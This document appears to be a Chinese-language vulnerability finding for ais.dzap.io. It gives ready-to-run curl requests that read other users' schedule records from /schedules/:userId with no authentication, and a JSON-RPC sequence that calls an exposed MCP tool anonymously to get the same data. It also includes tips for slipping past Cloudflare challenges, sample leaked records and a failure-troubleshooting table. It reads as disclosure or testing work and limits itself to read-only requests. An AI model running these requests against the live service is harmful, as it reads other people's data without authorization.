# ais.dzap.io GET /schedules/:userId 零鉴权跨用户读取调度记录（IDOR / BOLA）

## 0) 前置条件
- 端点：`https://ais.dzap.io/schedules/<userId>`
- 栈指纹：`server: cloudflare` + `x-powered-by: Express` + `x-cloud-trace-context`（GCP Cloud Run 回源）
- 零账号、零 Cookie、零 Authorization、零 api-key；无 403/CF 挑战
- 必须直连 `curl --noproxy '*'`（平台代理对该域无抓包记录，走代理常见 000 / TLS EOF / 响应改写 = 假阴性）
- 串行 ≥1s；只做点值抽样，禁止 userId 字典枚举

## 1) 主判据：匿名读到生产调度记录
```bash
H='https://ais.dzap.io'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
curl -sk --noproxy '*' -m 30 -H "User-Agent: $UA" -D hdr.txt "$H/schedules/user" -o body.json
```
期望 `HTTP/2 200`，`content-type: application/json; charset=utf-8`，`cf-cache-status: DYNAMIC`，body 约 5.7 KB：
```json
[{"id":"d63a1ace-33d4-4383-a368-24c491cf9d98","user_id":"user","chain":"Ethereum",
  "action":"buy","data":"{\"symbol\":\"TON\"}","time_trigger":"2023-10-09T00:00:00Z",
  "onchain_trigger":null,"status":"done","created_at":"2025-06-25T03:55:52.106Z",
  "updated_at":"2025-06-25T03:56:51.865Z"}, ...]
```
字段全集 = `action / chain / created_at / data / id / onchain_trigger / status / time_trigger / updated_at / user_id`
（实测 20 条，`created_at` 集中在同一分钟窗口，`time_trigger` 已过期）

**判据**：无任何认证头却拿到 key=某用户 名下的完整调度记录 → 读面完全没有归属校验（BOLA/IDOR）。

## 2) 对照：证明 userId 是可控字符串键，且服务端按 key 精确过滤
```bash
for k in USER 'user%20' test 1 8f3c1d92-7a4e-4b21-9c6d-2e5a70b41f13; do
  printf '%-40s ' "$k"
  curl -sk --noproxy '*' -o /tmp/o -w '%{http_code} %{size_download}\n' "$H/schedules/$k"; cat /tmp/o; echo
done
```
期望**全部 `200` + body `[]`（2 字节）**，无一例 401/403。

这一步同时排除两个常见误判：
- 不是"忽略路径参数返回全量"（那样任意 key 都会回同一份数据）；
- 不是"不存在即 403"的兜底页（404/403 才说明有鉴权或路由不存在）；
- `USER ≠ user` → **key 大小写敏感**，说明它真的是按字符串精确索引存储。

因此缺陷形态准确说是：**路由本身无鉴权 + 数据键可猜**（本例 `user` 这种通用键一撞即中）。换成随机 UUID 仍 200 空集，说明单条记录无法按 UUID 猜，但"通用键/弱键"是主要命中路径。

## 3) 第二条同源通道：MCP 工具面旁路（同一份数据，另一协议面）
```bash
A=(-sk --noproxy '*' -m 30 -H 'Content-Type: application/json' -H 'Accept: application/json, text/event-stream')
curl "${A[@]}" -D h1.txt -X POST "$H/mcp" -d '{"jsonrpc":"2.0","id":1,"method":"initialize",
  "params":{"protocolVersion":"2024-11-05","capabilities":{},"clientInfo":{"name":"probe","version":"1.0"}}}'
SID=$(grep -i '^mcp-session-id:' h1.txt | tr -d '\r' | awk '{print $2}')
curl "${A[@]}" -H "Mcp-Session-Id: $SID" -X POST "$H/mcp" \
  -d '{"jsonrpc":"2.0","id":20,"method":"tools/call","params":{"name":"GetAllSchedulesTool","arguments":{}}}' -o sched.sse
```
`GetAllSchedulesTool` 的 `inputSchema.required=[]`、`annotations.readOnlyHint=true`，匿名调用即 `200` / 约 8.3 KB，返回**与 HTTP 路径逐字段一致的同一份 20 条记录**。

**意义**：修 `/schedules/:userId` 而不管 `/mcp`，等于没修——同一张调度表在两个协议面上都对外开放。详见知识库条目 `dzap-ais-mcp-zeroauth-full-tool-surface`。

## 4) 危害边界（不夸大）
实测这 20 条记录：
- **不含** `private_key`、`user_account`、金额、calldata、签名
  （用 `0x[0-9a-fA-F]{40,64}` 正则全量扫描该 body，零命中）
- `data` 仅为 `{"symbol":"TON|NEWT|SEI|NOT|SYRUP"}` 这类 symbol-only 买入意图
- `status` 全为 `done`，`time_trigger` 为 2023 年已过期

所以定性是「零鉴权跨用户读取调度表」的数据泄露（medium），**不是**私钥/资金凭证泄露。别把它升级成资金面结论。
但它仍有情报价值：泄露 `chain/action/symbol/时间戳` 组合，可用于推测该服务的调度业务形态与活跃度，并为 MCP 工具面的越权结论提供同源旁证。

## 5) 常见失败原因
| 现象 | 原因 |
|---|---|
| 000 / TLS EOF / 响应被改写 | 走了代理，必须 `--noproxy '*'` |
| 403 + Cloudflare 挑战页 | 出口被风控/UA 过短；换桌面 Chrome UA、降速 |
| 任意 key 都 200 且返回同一份数据 | 说明该实现忽略了路径参数（更严重）；此时按路径参数处理逻辑重新定性 |
| 全部 401/403 | 目标已修复或加了鉴权层，本条不成立 |
| 只有 `user` 有数据 | 正常：数据键是弱键，说明该 key 历史上被默认使用/调试遗留 |

## 6) 证伪条件
- `/schedules/user` 在无凭据下返回 401/403 或空集 → 零鉴权读面判断为错；
- 换任意字符串 userId 都返回同一份数据 → "按 key 精确索引"判断为错（实测 USER / user%20 / test / 1 / 两个自造 UUID 全部 `[]`，已排除）；
- 记录里出现私钥/助记词/金额/签名 → 需上调危害定级（本次正则扫描零命中，未出现）。

## 7) 取证与边界
- 原始 body 与响应头落盘 `.../i116165/{bodies,hdrs}/`（r12~r15、r200_sched_user、m5_allsched、m2_tools）
- 本轮共 22 发（≤2 req/s，无 429），仅只读 GET + 一次只读工具调用；未调任何写面工具